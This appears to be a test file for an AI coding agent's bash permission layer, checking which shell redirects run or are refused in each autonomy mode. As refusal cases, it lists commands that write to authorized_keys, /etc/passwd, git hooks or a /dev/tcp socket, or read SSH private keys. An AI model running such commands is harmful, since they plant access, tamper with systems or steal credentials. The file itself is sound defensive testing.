// Redirection in the autonomous modes. The validators refused every `>` and `<` to a file in every mode, yolo
// included (`ls > files.txt` inside the project was "output redirection … could write to arbitrary files"), so the
// model spent a turn switching to file_edit. In auto-allow and bypassPermissions a redirect to a static path now runs:
// the permission layer judges each target, and a target that is not a static path is still refused.
//
// Safe by construction: refused and sensitive cases only reach bashPreflightBlock / PermissionManager.check, which
// never spawn anything. Real execution only writes inside a temporary directory.
import { describe, it } from 'node:test';
import * as assert from 'node:assert/strict';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { bashPreflightBlock } from '../src/tools/bash-command-prelude';
import { bashTool } from '../src/tools/bash';
import { PermissionManager } from '../src/permissions';
import type { ToolContext } from '../src/types';

const ctx = (mode: string, cwd = os.tmpdir()): ToolContext => ({ cwd, _parentPermissionMode: mode } as ToolContext);

describe('bash preflight: redirects to a static path', () => {
  const runsInYolo = [
    'ls > files.txt',
    'printf x >> log.txt',
    'wc -l < data.csv',
    'python3 t.py > out.txt 2>&1',
    "cat > notes.md <<'EOF'\nhi\nEOF",
    'sort < in.txt > out.txt',
  ];
  for (const command of runsInYolo) {
    it(`auto-allow and bypassPermissions run: ${JSON.stringify(command)}`, () => {
      assert.equal(bashPreflightBlock(command, ctx('auto-allow')), null);
      assert.equal(bashPreflightBlock(command, ctx('bypassPermissions')), null);
    });
    it(`ask, acceptEdits, auto and plan still refuse: ${JSON.stringify(command)}`, () => {
      for (const mode of ['ask', 'acceptEdits', 'auto', 'plan']) {
        assert.match(bashPreflightBlock(command, ctx(mode)) ?? '', /redirection/, mode);
      }
    });
  }

  const refusedEvenInYolo = [
    'echo x > $DEST',
    'echo x > ~/.ssh/authorized_keys',
    'echo x > *.conf',
    'cat < $SECRET',
    'echo x > /dev/tcp/203.0.113.1/80',
    'echo x > {a,b}.txt',
  ];
  for (const command of refusedEvenInYolo) {
    it(`auto-allow still refuses a non-static target: ${command}`, () => {
      assert.ok(bashPreflightBlock(command, ctx('auto-allow')), command);
    });
  }
});

describe('the permission layer judges static redirect targets in auto-allow', () => {
  const asks = ['echo x >> /etc/passwd', 'cat < /home/u/.ssh/id_rsa', 'echo x > /home/u/.aws/credentials', 'echo x > .git/hooks/pre-commit', 'echo x > .ami/settings.json'];
  for (const command of asks) {
    it(`asks: ${command}`, async () => {
      assert.equal(await new PermissionManager('auto-allow', []).check('bash', { command }), 'ask');
    });
  }
  it('allows a redirect into the project', async () => {
    assert.equal(await new PermissionManager('auto-allow', []).check('bash', { command: 'ls > files.txt' }), 'allow');
  });
});

describe('the bash tool writes through a redirect in auto-allow', () => {
  it('creates the file and reads it back; ask mode still refuses', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'redir-'));
    const prev = process.env.AMI_SANDBOX; process.env.AMI_SANDBOX = 'off';
    try {
      const r = await bashTool.execute({ command: 'printf hello > out.txt && cat < out.txt' }, ctx('auto-allow', dir));
      assert.equal(r.isError, false, r.output);
      assert.match(r.output, /hello/);
      assert.equal(fs.readFileSync(path.join(dir, 'out.txt'), 'utf8'), 'hello');
      const refused = await bashTool.execute({ command: 'printf x > other.txt' }, ctx('ask', dir));
      assert.equal(refused.isError, true);
      assert.ok(!fs.existsSync(path.join(dir, 'other.txt')));
    } finally {
      if (prev === undefined) delete process.env.AMI_SANDBOX; else process.env.AMI_SANDBOX = prev;
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});
